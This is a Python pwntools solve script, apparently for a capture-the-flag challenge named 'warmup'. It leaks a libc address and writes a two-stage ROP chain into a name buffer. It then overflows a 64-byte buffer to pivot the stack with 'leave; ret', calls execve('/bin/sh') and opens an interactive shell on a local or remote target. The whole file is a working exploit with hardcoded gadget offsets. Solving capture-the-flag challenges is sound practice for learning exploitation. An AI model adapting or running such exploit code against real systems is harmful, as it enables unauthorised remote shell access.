from pwn import *
import sys

# python3 solve.py                 local binary with the provided libc
# python3 solve.py <host> <port>   remote

libc = ELF("./libc.so.6", checksec=False)


def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process("./warmup_patched")


chall = conn()


def leak():
    return int(chall.recv(14).decode(), 16)


def p(val):
    return p64(val, endian='little')


def _pad(val, num):
    ret = val
    while len(ret) < num:
        ret += b'a'
    return ret


libc.address = leak() - 0x87bd0
log.info(f"libc: {hex(libc.address)}")

pop_rdi = libc.address + 0x10f75b
pop_rsi = libc.address + 0x110b7c
pop_rax = libc.address + 0xdd237
syscall = libc.address + 0x288b5
_bin_sh = libc.address + 0x1cb42f
pop_rdx_leave = libc.address + 0x9819d      # pop rdx; leave; ret

_ret = 0x401281
_leave = 0x401280                           # leave; ret
_name = 0x404060

# first stage: rbp = name + 0x100, rdx = 0, then "leave" jumps to name + 0x100
payload = p(_name + 0x100) + p(pop_rdx_leave) + p(0) * 10
payload = _pad(payload, 0x100)
# second stage: execve("/bin/sh", 0, 0)
payload += p(_ret) + p(_ret) + p(pop_rdi) + p(_bin_sh) + p(pop_rsi) + p(0)
payload += p(pop_rax) + p(0x3b) + p(syscall)
chall.sendlineafter(b'name>>', payload)

# overflow: saved rbp = name, return address = leave; ret
payload = b'a' * 64 + p(_name) + p(_leave)
chall.sendlineafter(b'alright>>', payload)

chall.interactive()
